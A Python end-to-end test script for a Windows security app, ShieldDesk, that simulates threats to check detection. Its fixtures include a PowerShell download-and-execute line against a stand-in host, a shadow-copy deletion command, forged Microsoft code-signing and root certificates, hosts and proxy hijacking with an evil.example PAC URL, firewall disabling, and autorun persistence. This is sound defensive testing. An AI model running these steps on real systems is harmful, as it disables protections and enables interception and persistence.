import base64
import hashlib
import http.client
import http.cookiejar
import json
import os
import re
import shutil
import socket
import ssl
import subprocess
import sys
import threading
import time
import urllib.request
import zipfile
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
exe, writer = (str(Path(x).resolve()) for x in sys.argv[1:3])
home = Path.home()
data = Path(os.environ["LOCALAPPDATA"]) / "ShieldDesk"
downloads, documents = home / "Downloads", home / "Documents"
for d in (downloads, documents, home / "Desktop", home / "Pictures"):
    d.mkdir(exist_ok=True)
failed = []


def result(name, ok, detail=""):
    print(("PASS" if ok else "FAIL"), name, "|", detail, flush=True)
    if not ok:
        failed.append(name)
        text = str(detail).replace("%", "%25").replace("\r", "").replace("\n", "%0A")
        print(f"::error title={name}::{text[:900]}", flush=True)


class App:
    def __init__(self, *args):
        self.p = subprocess.Popen([exe, "-bg", *args])
        for _ in range(60):
            time.sleep(0.5)
            if (data / "session").exists():
                break
        self.link = (data / "session").read_text()
        self.base = self.link.split("/?")[0]
        self.web = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.web.open(self.link).read()

    def api(self, path, body=None):
        r = urllib.request.Request(self.base + path, headers={"X-Shield": "1"}, data=json.dumps(body).encode() if body else None)
        return json.load(self.web.open(r, timeout=180))

    def do(self, act, id="", on=False):
        return self.api("/api/do", {"act": act, "id": id, "on": on})["error"]

    def state(self):
        return self.api("/api/state")

    def wait(self, test, seconds=20):
        end = time.time() + seconds
        while time.time() < end:
            s = self.state()
            v = test(s)
            if v:
                return v
            time.sleep(0.3)
        return None


a = App()
expected = {"busy.exe", "unknown.exe", "svchost.exe", "vssadmin.exe", "ShieldDesk.exe"}
wrongly = []


def watch():
    while True:
        try:
            for x in a.state()["frozen"]:
                if x["name"] not in expected:
                    a.do("resume", x["id"])
                    wrongly.append(x["name"] + " " + x["path"] + " " + x["why"])
                    result("froze an innocent program", False, wrongly[-1])
        except Exception:
            pass
        time.sleep(0.4)


threading.Thread(target=watch, daemon=True).start()
s = a.state()
result("start", s["on"] and not s["broken"] and s["canaries"] >= 8, {k: s[k] for k in ("dirs", "broken", "canaries", "startup")})

checks = a.api("/api/check")
for c in checks:
    print("  check", c["result"], c["name"], c["detail"], flush=True)
soft = {"雲端病毒查詢", "惡意網址名單", "外洩密碼查詢", "讀取 Windows 防護"}
bad = [c["name"] + "：" + c["detail"] for c in checks if c["result"] != "ok" and c["name"] not in soft]
result("self check", not bad, bad)

(downloads / "a.pdf.exe").write_bytes(b"MZ" + b"\0" * 200)
(downloads / "photo.jpg").write_bytes(b"MZ" + b"\0" * 200)
(downloads / "ok.pdf").write_bytes(b"%PDF-1.7 " + b"text " * 40)
(downloads / "b.ps1").write_text("$w.DownloadString('http://a.example') | IEX; Invoke-Expression $x")
(downloads / "b.ps1:Zone.Identifier").write_text("[ZoneTransfer]\nZoneId=3\n")
with zipfile.ZipFile(downloads / "m.docx", "w") as z:
    z.writestr("word/vbaProject.bin", "x")
time.sleep(8)
left = {x.name for x in downloads.iterdir()}
result("disguised files", not left & {"a.pdf.exe", "photo.jpg", "b.ps1", "m.docx"} and "ok.pdf" in left, sorted(left))

held = [h for h in a.state()["held"] if h["path"].endswith("photo.jpg")]
e = a.do("restore", held[0]["id"]) if held else "not held"
time.sleep(3)
result("restore", not e and (downloads / "photo.jpg").exists(), e)

busy = home / "busy.exe"
shutil.copy(writer, busy)


def drill():
    a.do("drill")
    time.sleep(1)
    return a.wait(lambda s: s["drill"]["done"] and s["drill"], 40) or a.state()["drill"]


runs = [drill() for _ in range(4)]
noise = subprocess.Popen([str(busy), "busy", str(home / "busy.log")])
time.sleep(6)
runs += [drill() for _ in range(3)]
noise.kill()
print("  event drills", [(d["caught"], d["lost"], d["took"]) for d in runs], flush=True)
result("drill", all(d["caught"] and d["saved"] == d["lost"] for d in runs), runs)

work = documents / "shielddesk-test-files"
work.mkdir()
source = {}
for i in range(90):
    name = f"{i:02}." + ("docx" if i % 3 == 0 else "jpg" if i % 3 == 1 else "pdf")
    source[name] = {"docx": b"PK\3\4", "jpg": b"\xff\xd8\xff", "pdf": b"%PDF"}[name[3:]] + os.urandom(3000)
    (work / name).write_bytes(source[name])
time.sleep(14)
s = a.state()
result("no false alarm", not s["frozen"], [e["title"] for e in s["events"][:4]])
result("backup", s["vault"]["files"] >= 90, s["vault"])
unknown = home / "unknown.exe"
shutil.copy(writer, unknown)
noise = subprocess.Popen([str(busy), "busy", str(home / "busy.log")])
time.sleep(6)
p = subprocess.Popen([str(unknown), "write", str(work)])
a.wait(lambda s: [x for x in s["frozen"] if x["pid"] == p.pid], 20)
time.sleep(2)
f = a.state()["frozen"]
print("  event order", [e["title"] for e in reversed(a.state()["events"][:4])], flush=True)
lost = sum((work / n).read_bytes() != b for n, b in source.items())
result("freeze unknown writer", len(f) == 1 and f[0]["pid"] == p.pid and lost < 30, {"frozen": [x["name"] for x in f], "lost": lost})
noise.kill()
for x in f:
    a.do("kill", x["id"])
time.sleep(1)
result("end writer", p.poll() is not None)
p.kill()
a.do("recover")
wrong = sum(not (work / n).exists() or (work / n).read_bytes() != b for n, b in source.items())
result("recover", wrong == 0, wrong)
time.sleep(3)
result("quiet after recover", not a.state()["frozen"], a.state()["frozen"])

fake = home / "svchost.exe"
shutil.copy(writer, fake)
p = subprocess.Popen([str(fake)])
f = a.wait(lambda s: s["frozen"], 10) or []
result("fake system name", any(x["pid"] == p.pid for x in f), [(x["name"], x["path"]) for x in f])
for x in f:
    a.do("kill", x["id"])
p.kill()
fake = home / "vssadmin.exe"
shutil.copy(writer, fake)
p = subprocess.Popen([str(fake), "delete", "shadows", "/all"])
f = a.wait(lambda s: s["frozen"], 10) or []
result("restore point removal", any(x["pid"] == p.pid for x in f), [(x["name"], x["why"]) for x in f])
for x in f:
    a.do("kill", x["id"])
p.kill()

p = subprocess.Popen([str(unknown), "connect", "github.com:443"])
time.sleep(4)
c = a.api("/api/conns")
mine = [x for x in c if x["path"].lower() == str(unknown).lower()]
result("connections", bool(mine) and mine[0]["count"] > 0 and mine[0]["sign"] == "none", mine or c[:3])
others = {x["name"]: x["sign"] for x in c}
print("  signatures", others, flush=True)
e = a.do("firewall", str(unknown), True)
rules = subprocess.run(["powershell", "-NoProfile", "-Command", "(Get-NetFirewallRule -Name 'ShieldDesk-*' -ErrorAction SilentlyContinue | Measure-Object).Count"], capture_output=True, text=True).stdout.strip()
result("firewall block", not e and rules == "1", [e, rules])
e = a.do("firewall", str(unknown), False)
result("firewall unblock", not e, e)
p.kill()

h = a.api("/api/harden?fresh=1")
print("  harden", h, flush=True)
result("read windows settings", "firewall" in h and "ext" in h, h)
e = a.do("fix", "ext", True)
h = a.api("/api/harden?fresh=1")
result("show extensions", not e and h.get("ext") is True, [e, h.get("ext")])

subprocess.run(["powershell", "-NoProfile", "-Command", "Set-NetFirewallProfile -All -Enabled False"])
h = a.api("/api/harden?fresh=1")
hit = [x["title"] for x in a.state()["events"] if "防火牆被關閉" in x["title"]]
e = a.do("fix", "firewall", True)
again = a.api("/api/harden?fresh=1").get("firewall")
result("notice firewall turned off", h.get("firewall") is False and bool(hit) and not e and again is True, [h.get("firewall"), hit, e, again])

run = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
subprocess.run(["reg", "add", run, "/v", "Sample App", "/t", "REG_EXPAND_SZ", "/d", '"%USERPROFILE%\\unknown.exe" -x', "/f"], check=True, capture_output=True)
folder = Path(os.environ["APPDATA"]) / "Microsoft/Windows/Start Menu/Programs/Startup"
(folder / "sample.cmd").write_text("rem")
key = "使用者登入：Sample App"
before = {x["id"]: x for x in a.api("/api/startup")}
e = [a.do("startup", key, False), a.do("startup", "啟動資料夾：sample.cmd", False)]
gone = subprocess.run(["reg", "query", run, "/v", "Sample App"], capture_output=True).returncode != 0 and not (folder / "sample.cmd").exists()
listed = {x["id"]: x["on"] for x in a.api("/api/startup")}
e += [a.do("startup", key, True), a.do("startup", "啟動資料夾：sample.cmd", True)]
back = subprocess.run(["reg", "query", run, "/v", "Sample App"], capture_output=True, text=True).stdout
result("startup switch", e == [""] * 4 and gone and listed[key] is False and "REG_EXPAND_SZ" in back and "%USERPROFILE%" in back and (folder / "sample.cmd").exists() and before[key]["sign"] == "none", [e, gone, listed.get(key), back.strip(), before.get(key)])
(folder / "sample.cmd").unlink()
subprocess.run(["reg", "delete", run, "/v", "Sample App", "/f"], capture_output=True)

ext = Path(os.environ["LOCALAPPDATA"]) / "Google/Chrome/User Data/Default/Extensions" / ("a" * 32) / "1.0_0"
(ext / "_locales/en").mkdir(parents=True)
(ext / "manifest.json").write_text(json.dumps({"name": "__MSG_appName__", "version": "1.0", "default_locale": "en", "permissions": ["cookies", "debugger"], "host_permissions": ["<all_urls>"]}))
(ext / "_locales/en/messages.json").write_text(json.dumps({"appname": {"message": "Sample"}}))
found = [x for x in a.api("/api/extensions") if x["id"] == "a" * 32]
result("browser extensions", len(found) == 1 and found[0]["name"] == "Sample" and found[0]["level"] == "high" and len(found[0]["powers"]) == 3, found)

e = a.do("menu", "", True)
command = subprocess.run(["reg", "query", r"HKCU\Software\Classes\Directory\shell\ShieldDesk\command", "/ve"], capture_output=True, text=True).stdout
star = subprocess.run(["reg", "query", r"HKCU\Software\Classes\*\shell\ShieldDesk\command", "/ve"], capture_output=True).returncode
on = a.state()["menu"]
off = a.do("menu", "", False)
result("right click menu", not e and on and "-scan" in command and star == 0 and not off and not a.state()["menu"], [e, on, command.strip(), star, off])

target = home / "check me.txt"
target.write_text("hello")
subprocess.run([exe, "-scan", str(target)], timeout=30)
hit = a.wait(lambda s: [x for x in s["events"] if x["path"] == str(target)], 60)
result("scan one file", bool(hit) and "沒有發現問題" in hit[0]["title"], hit)

forged = home / "forged.exe"
shutil.copy(writer, forged)
made = subprocess.run(["powershell", "-NoProfile", "-Command", f"$c = New-SelfSignedCertificate -Type CodeSigningCert -Subject 'CN=Microsoft Corporation' -CertStoreLocation Cert:\\CurrentUser\\My; Set-AuthenticodeSignature -FilePath '{forged}' -Certificate $c | Out-Null; Set-Content -Path '{forged}' -Stream Zone.Identifier -Value '[ZoneTransfer]','ZoneId=3'; (Get-AuthenticodeSignature '{forged}').SignerCertificate.Subject"], capture_output=True, text=True).stdout.strip()
subprocess.run([exe, "-scan", str(forged)], timeout=30)
hit = a.wait(lambda s: [x for x in s["events"] if x["path"] == str(forged)], 60)
result("untrusted signature", "Microsoft" in made and bool(hit) and any("無法信任" in x["title"] + x["detail"] for x in hit), [made, hit])

rounds = []
for turn in range(5):
    room = documents / f"shielddesk-test-round-{turn}"
    room.mkdir()
    files = {f"{i:02}.jpg": b"\xff\xd8\xff" + os.urandom(3000) for i in range(90)}
    for name, body in files.items():
        (room / name).write_bytes(body)
    time.sleep(6)
    noise = subprocess.Popen([str(busy), "busy", str(home / "busy.log")])
    time.sleep(6)
    p = subprocess.Popen([str(unknown), "write", str(room)])
    a.wait(lambda s: [x for x in s["frozen"] if x["pid"] == p.pid], 20)
    time.sleep(2)
    f = a.state()["frozen"]
    rounds.append(([x["name"] for x in f], sum((room / n).read_bytes() != b for n, b in files.items())))
    for x in f:
        a.do("kill", x["id"])
    p.kill()
    noise.kill()
    time.sleep(8)
result("freeze every time", all(names == ["unknown.exe"] and lost < 30 for names, lost in rounds), rounds)

etc = Path(os.environ["SystemRoot"]) / "System32/drivers/etc/hosts"
etc.write_text(etc.read_text() + "\n# 中文註解\n6.6.6.6 www.facebook.com\n10.1.2.3 keep.example.test\n".encode("utf-8").decode("latin-1"), encoding="latin-1")
settings = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
subprocess.run(["reg", "add", settings, "/v", "ProxyServer", "/d", "6.6.6.6:8080", "/f"], check=True, capture_output=True)
subprocess.run(["reg", "add", settings, "/v", "ProxyEnable", "/t", "REG_DWORD", "/d", "1", "/f"], check=True, capture_output=True)
subprocess.run(["reg", "add", settings, "/v", "AutoConfigURL", "/d", "http://evil.example/a.pac", "/f"], check=True, capture_output=True)
subprocess.run(["powershell", "-NoProfile", "-Command", r"$c = New-SelfSignedCertificate -Subject 'CN=Microsoft Fake Root' -CertStoreLocation Cert:\LocalMachine\My; Export-Certificate -Cert $c -FilePath fake.cer | Out-Null; Import-Certificate -FilePath fake.cer -CertStoreLocation Cert:\LocalMachine\Root | Out-Null"], check=True)
told = a.wait(lambda s: {"網站位址被竄改", "代理伺服器被更改", "代理設定被更改", "新增了根憑證"} <= {x["title"] for x in s["events"]}, 40)
kinds = {x["kind"]: x for x in a.api("/api/tamper")}
print("  event told", [x["title"] for x in a.state()["events"][:10]], flush=True)
result("notice tampering", {"hosts", "proxy", "script", "machine"} <= set(kinds) and bool(told), list(kinds.values()))
print("  event roots", [x["name"] for x in a.api("/api/tamper") if x["kind"] == "machine"], flush=True)
fake = {"www.facebook.com", "根憑證 Microsoft Fake Root"}
errors = [a.do("untamper", x["id"]) for x in a.api("/api/tamper") if x["name"] in fake or x["kind"] in ("proxy", "script")]
left = [x["name"] for x in a.api("/api/tamper") if x["kind"] not in ("note", "machine") or x["name"] in fake]
content = etc.read_bytes()
result("undo tampering", len(errors) == 4 and not any(errors) and left == ["keep.example.test"] and b"# 6.6.6.6 www.facebook.com" in content and "中文註解".encode() in content, [errors, left, content[-160:]])

letter = b"Authentication-Results: x; spf=fail; dmarc=fail\r\nFrom: \"PayPal\" <a@malware.testcategory.com>\r\nSubject: test\r\nContent-Type: text/html\r\n\r\n<a href='https://malware.testcategory.com/'>paypal.com</a>"
request = urllib.request.Request(a.base + "/api/letter", letter, {"X-Shield": "1"})
judged = json.loads(a.web.open(request, timeout=60).read())
found = {x["name"] for x in judged["list"]}
result("letter check", {"寄件人名稱和地址不符", "寄件人驗證失敗", "連結文字和實際網站不同", "連結在惡意網站名單上"} <= found, judged)

weak = a.api("/api/harden?fresh=1")
print("  weak points", {k: weak.get(k) for k in ("rdp", "smb1", "uac", "autologin", "guest")}, flush=True)
errors = [a.do("fix", k, True) for k in ("smb1", "autologin", "guest")]
strong = a.api("/api/harden?fresh=1")
result("fix weak points", not any(errors) and all(k in weak for k in ("rdp", "smb1", "uac", "autologin", "guest")) and all(strong[k] is True for k in ("smb1", "autologin", "guest")), [errors, strong])

e = a.do("report")
paper = [x for x in (home / "Desktop").glob("資安報告*.html")]
text = paper[0].read_text(encoding="utf-8") if paper else ""
result("report", not e and "系統防護" in text and "www.facebook.com" in text and "<script" not in text, [e, len(text)])

stick = home / "stick"
(stick / "照片").mkdir(parents=True)
(stick / "照片.exe").write_bytes(b"MZ" + b"\1" * 80)
(stick / "autorun.inf").write_text("[autorun]\nopen=x.exe")
(stick / "作業.lnk").write_bytes(b"L\0\0\0" + r"C:\Windows\System32\cmd.exe /c start x".encode("utf-16le"))
(stick / "照片" / "ok.pdf").write_bytes(b"%PDF-1.7 " + b"text " * 40)
subprocess.run(["attrib", "+h", "+s", str(stick / "照片")], check=True)
subprocess.run(["subst", "X:", str(stick)], check=True)
a.do("scanpath", "X:\\")
done = a.wait(lambda s: [x for x in s["events"] if x["title"] == "隨身碟檢查完成"], 40)
left = sorted(x.name for x in stick.iterdir())
shown = "H" not in subprocess.run(["attrib", str(stick / "照片")], capture_output=True, text=True).stdout.split(":")[0]
result("removable drive", bool(done) and left == ["照片"] and shown and (stick / "照片" / "ok.pdf").exists(), [left, shown, done and done[0]["detail"]])
subprocess.run(["subst", "X:", "/d"])

e = a.do("autostart", "", True)
on = a.state()["autostart"]
a.do("autostart", "", False)
result("autostart", not e and on and not a.state()["autostart"], [e, on])

a.do("clipboard", "", True)
subprocess.run(["powershell", "-NoProfile", "-Command", "Set-Clipboard 'https://www.apple.com.id-verify.example/login'"])
hit = a.wait(lambda s: [e for e in s["events"] if "複製" in e["title"]], 8)
result("clipboard link", bool(hit), hit and hit[0]["detail"])

look = a.api("/api/lookup?host=malware.testcategory.com")["result"]
result("malicious site lookup", look == "blocked", look)
leak = a.api("/api/leak?p=5BAA6")
result("leaked password lookup", leak["ok"] and "1E4C9B93F3F0682250B6CF8331B7EE68FD8" in leak["text"], leak["ok"])
e = a.do("updatecheck")
result("update check", not e, [e, a.state()["update"]])

find = a.api("/api/class", {"act": "open", "pass": "test-password-1", "name": "test"})["error"]
k = a.state()["class"]
result("group opens", not find and k["role"] == "teacher", [find, k.get("code")])
u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
u.settimeout(5)
u.sendto(b"SHIELDDESK1 0123456789abcdef", ("127.0.0.1", 47811))
try:
    beacon = json.loads(u.recv(2048))
    code = k["code"].replace("-", "")
    number = 0
    for ch in code:
        number = number * 32 + "0123456789ABCDEFGHJKMNPQRSTVWXYZ".index(ch)
    raw = number.to_bytes(10, "big")
    host = ".".join(map(str, raw[:4]))
    context = ssl.create_default_context()
    context.check_hostname, context.verify_mode = False, ssl.CERT_NONE

    def post(path, body):
        c = http.client.HTTPSConnection(host, 47810, context=context, timeout=10)
        c.connect()
        assert hashlib.sha256(c.sock.getpeercert(True)).hexdigest() == beacon["print"]
        c.request("POST", path, json.dumps(body))
        return json.loads(c.getresponse().read() or b"null")

    token = post("/join", {"name": "05"})["token"]
    post("/sync", {"token": token, "status": {"guard": True}, "results": []})
    pupils = a.state()["class"]["pupils"]
    a.api("/api/class", {"act": "send", "ids": [pupils[0]["id"]], "do": "scan"})
    got = post("/sync", {"token": token, "status": {"guard": True}, "results": []})
    result("group connection", beacon["name"] == "test" and pupils[0]["name"] == "05" and got["cmds"][0]["act"] == "scan", got)
except Exception as x:
    result("group connection", False, repr(x))
a.api("/api/class", {"act": "leave"})

e = a.do("fix", "dns", True)
h = a.api("/api/harden?fresh=1")
result("dns filter on", not e and h.get("dns") is True, [e, h.get("dns")])
e = a.do("fix", "dns", False)
result("dns filter off", not e, e)

mem = subprocess.run(["powershell", "-NoProfile", "-Command", f"$p=Get-Process -Id {a.p.pid}; '{{0:N1}} MB, {{1:N1}} s CPU' -f ($p.WorkingSet64/1MB), $p.CPU"], capture_output=True, text=True).stdout.strip()
print("  resource", mem, flush=True)
for e in a.state()["events"]:
    if "找不到" in e["title"] + e["detail"] or "中斷" in e["title"]:
        print("  event", e["title"], e["detail"], e["path"], flush=True)
a.do("quit")
time.sleep(4)
hidden = [str(x) for d in (downloads, documents, home / "Desktop", home / "Pictures") for x in d.glob("*帳務備份*")]
result("clean exit", a.p.poll() is not None and not hidden, hidden)
source_dir, old = Path("old-src").resolve(), Path("old-app").resolve() / "ShieldDesk.exe"
shutil.copytree("windows", source_dir)
main = source_dir / "main.go"
main.write_text(re.sub(r'const version = ".*"', 'const version = "1.0.0"', main.read_text(encoding="utf-8")), encoding="utf-8")
old.parent.mkdir()
subprocess.run(["go", "build", "-trimpath", "-ldflags", "-H windowsgui", "-o", str(old), "."], cwd=source_dir, check=True)
if (data / "session").exists():
    (data / "session").unlink()
exe = str(old)
a = App()
before = a.state()["update"]["version"]
first = a.p.pid
check = a.do("updatecheck")
ready = a.state()["update"]
print("  update", before, check, ready, flush=True)
try:
    started = a.do("update")
except Exception as x:
    started = repr(x)
time.sleep(15)
after = None
for _ in range(20):
    try:
        link = (data / "session").read_text()
        a.base = link.split("/?")[0]
        a.web.open(link).read()
        after = a.state()["update"]["version"]
        break
    except Exception:
        time.sleep(1)
result("automatic update", before == "1.0.0" and after == ready["latest"] and not old.with_name(old.name + ".old").exists(), [before, after, started, sorted(x.name for x in old.parent.iterdir())])
seen = subprocess.run(["powershell", "-NoProfile", "-Command", f"$s = Get-AuthenticodeSignature '{old}'; $s.Status; [Convert]::ToBase64String($s.SignerCertificate.RawData)"], capture_output=True, text=True).stdout.split()
pin = json.loads(Path("release/signers.json").read_text())["windows_apple_signer"]
result("updated file is signed", len(seen) == 2 and seen[0] in ("UnknownError", "NotTrusted") and hashlib.sha256(base64.b64decode(seen[1])).hexdigest() == pin, seen[:1])
if after:
    a.do("quit")
    time.sleep(3)
print("failed:", failed)
sys.exit(1 if failed else 0)
